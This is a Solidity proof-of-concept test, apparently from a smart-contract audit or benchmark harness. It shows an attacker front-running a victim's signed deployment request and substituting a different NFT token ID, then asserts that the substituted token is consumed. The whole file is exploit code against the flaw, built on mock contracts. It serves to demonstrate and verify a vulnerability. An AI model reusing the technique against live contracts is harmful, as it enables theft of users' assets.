// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        assertEq(blueprint.getLatestDeploymentRequestID(victim), bytes32(0), "victim already has request");

        vm.prank(attacker);
        bytes32 reqID = blueprint.createAgentWithSigWithNFT(pid, proposal, privateWorker, serverURL, sig, 2);

        assertTrue(reqID != bytes32(0), "request not created");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "substituted tokenId not consumed");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 0, "intended tokenId should remain unused");
        assertEq(blueprint.getLatestDeploymentRequestID(victim), reqID, "victim latest request mismatch");
        assertEq(blueprint.getLatestUserProjectID(victim), pid, "victim project mismatch");
    }
}
